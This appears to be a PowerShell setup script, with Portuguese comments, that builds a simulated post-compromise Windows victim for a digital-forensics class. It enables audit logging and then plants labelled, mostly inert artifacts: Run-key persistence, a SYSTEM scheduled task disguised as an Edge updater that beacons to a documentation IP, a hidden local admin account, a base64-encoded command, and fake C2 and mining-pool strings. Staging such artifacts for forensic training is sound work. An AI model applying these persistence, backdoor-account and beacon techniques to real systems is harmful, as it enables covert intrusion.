<powershell>
# =============================================================================
# userdata-victim-windows.ps1: planta o "estado pós-comprometimento" na vítima
# Windows Server 2022 (opcional, enable_windows_victim = true)
# -----------------------------------------------------------------------------
# IMPORTANTE: TODOS os artefatos abaixo são INERTES e marcados como LAB.
#   - O "implante" só dorme; não executa nada vindo de fora.
#   - O beacon vai para um IP de DOCUMENTAÇÃO (RFC 5737, TEST-NET), que não
#     roteia para lugar nenhum: gera IOC em VPC Flow Logs, sem risco.
#   - O comando codificado só imprime um marcador.
# O objetivo é dar artefatos REALISTAS PARA ANALISAR, não malware funcional.
# =============================================================================
$ErrorActionPreference = "Continue"
Start-Transcript -Path "C:\Windows\Temp\lab-setup.log" -Append

$IncidentTs = Get-Date "2025-11-18T03:14:07"
$Lab = "C:\ProgramData\SysHealth"
New-Item -ItemType Directory -Force -Path $Lab | Out-Null

# --- FORENSIC READINESS: o que um bom ambiente já teria ligado ----------------
# Auditoria de criação de processo com linha de comando (evento 4688)
auditpol /set /subcategory:"Process Creation" /success:enable /failure:enable
New-Item -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit" -Force | Out-Null
Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit" `
    -Name ProcessCreationIncludeCmdLine_Enabled -Value 1 -Type DWord
# Auditoria de conta de usuário e grupo (4720, 4732) e de tarefa agendada (4698)
auditpol /set /subcategory:"User Account Management" /success:enable
auditpol /set /subcategory:"Security Group Management" /success:enable
auditpol /set /subcategory:"Other Object Access Events" /success:enable
# PowerShell Script Block Logging (evento 4104)
New-Item -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" -Force | Out-Null
Set-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" `
    -Name EnableScriptBlockLogging -Value 1 -Type DWord
# Log da Tarefa Agendada (Operational)
wevtutil sl Microsoft-Windows-TaskScheduler/Operational /e:true

# --- Ferramentas pré-instaladas para a aula fluir após a quarentena ----------
# AWS CLI v2 (para enviar o dump ao bucket de evidências) e WinPmem (memória).
# Normalmente o perito traz seus próprios binários; aqui deixamos prontos.
try {
    Invoke-WebRequest -UseBasicParsing -Uri "https://awscli.amazonaws.com/AWSCLIV2.msi" -OutFile "C:\Windows\Temp\AWSCLIV2.msi"
    Start-Process msiexec.exe -Wait -ArgumentList "/i C:\Windows\Temp\AWSCLIV2.msi /qn"
} catch { Write-Output "AWS CLI: instale manualmente durante o lab" }

New-Item -ItemType Directory -Force -Path "C:\Tools" | Out-Null
try {
    Invoke-WebRequest -UseBasicParsing `
        -Uri "https://github.com/Velocidex/WinPmem/releases/download/v4.0.rc1/winpmem_mini_x64_rc2.exe" `
        -OutFile "C:\Tools\winpmem_mini_x64.exe"
} catch { Write-Output "WinPmem: baixe manualmente durante o lab" }

# --- ARTEFATO 1: "implante" INERTE com nome que imita processo do sistema ----
$implante = @'
# LAB-ARTIFACT: falso implante do laboratorio (nao faz nada; apenas mantem o processo vivo)
while ($true) { Start-Sleep -Seconds 30 }
'@
Set-Content -Path "$Lab\svchost.ps1" -Value $implante -Encoding ASCII

# --- ARTEFATO 2: persistência por chave Run ---------------------------------
Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" -Name "SysHealth" `
    -Value "powershell.exe -NoProfile -WindowStyle Hidden -File $Lab\svchost.ps1"

# --- ARTEFATO 3: tarefa agendada que faz "beacon" para TEST-NET --------------
$acao = New-ScheduledTaskAction -Execute "powershell.exe" `
    -Argument "-NoProfile -WindowStyle Hidden -Command `"try { Invoke-WebRequest -UseBasicParsing -TimeoutSec 3 http://203.0.113.10/c2 } catch {}`""
$gatilho = New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(2) -RepetitionInterval (New-TimeSpan -Minutes 5)
Register-ScheduledTask -TaskName "MicrosoftEdgeUpdateTaskMachineCoreLab" -Action $acao -Trigger $gatilho `
    -User "SYSTEM" -RunLevel Highest -Description "LAB-ARTIFACT: persistencia plantada (beacon inofensivo p/ TEST-NET)" | Out-Null

# --- ARTEFATO 4: conta local criada pelo "atacante" (eventos 4720 e 4732) -----
# Senha aleatória descartada na hora: ninguém usa esta conta, e não há RDP aberto.
$bytes = New-Object byte[] 24
[Security.Cryptography.RandomNumberGenerator]::Create().GetBytes($bytes)
$senha = ConvertTo-SecureString ([Convert]::ToBase64String($bytes) + "aA1!") -AsPlainText -Force
New-LocalUser -Name "svc-backup" -Password $senha -Description "LAB-ARTIFACT: conta criada pelo atacante" | Out-Null
Add-LocalGroupMember -Group "Administrators" -Member "svc-backup"
Remove-Variable senha, bytes

# --- ARTEFATO 5: comando codificado (aparece no 4104 e no 4688) --------------
$cmd = 'Write-Output "LAB ARTIFACT - INC-001 - comando codificado inerte"'
$enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd))
Start-Process powershell.exe -ArgumentList "-NoProfile -EncodedCommand $enc" -Wait -WindowStyle Hidden

# --- ARTEFATO 6: "documento" baixado e nota de resgate falsa -----------------
Set-Content -Path "C:\Users\Public\Downloads\fatura-novembro.pdf.exe" -Encoding ASCII `
    -Value "LAB-ARTIFACT: arquivo com extensao dupla (texto inerte, nao e executavel)"
Set-Content -Path "$Lab\config.ini" -Encoding ASCII -Value @"
; LAB-ARTIFACT (IOCs de string, sem funcao real)
c2=http://203.0.113.10/c2
pool=pool.mineroexemplo.invalid:3333
"@

# Carimbo de tempo do incidente (para a linha do tempo, como na vítima Linux)
foreach ($f in @("$Lab\svchost.ps1", "$Lab\config.ini", "C:\Users\Public\Downloads\fatura-novembro.pdf.exe")) {
    $item = Get-Item $f
    $item.CreationTime = $IncidentTs
    $item.LastWriteTime = $IncidentTs
}

# Inicia o implante agora (o processo precisa estar vivo para a captura de memória)
Start-Process powershell.exe -ArgumentList "-NoProfile -WindowStyle Hidden -File $Lab\svchost.ps1" -WindowStyle Hidden

Write-Output "LAB SETUP CONCLUIDO em $(Get-Date)"
Stop-Transcript
</powershell>
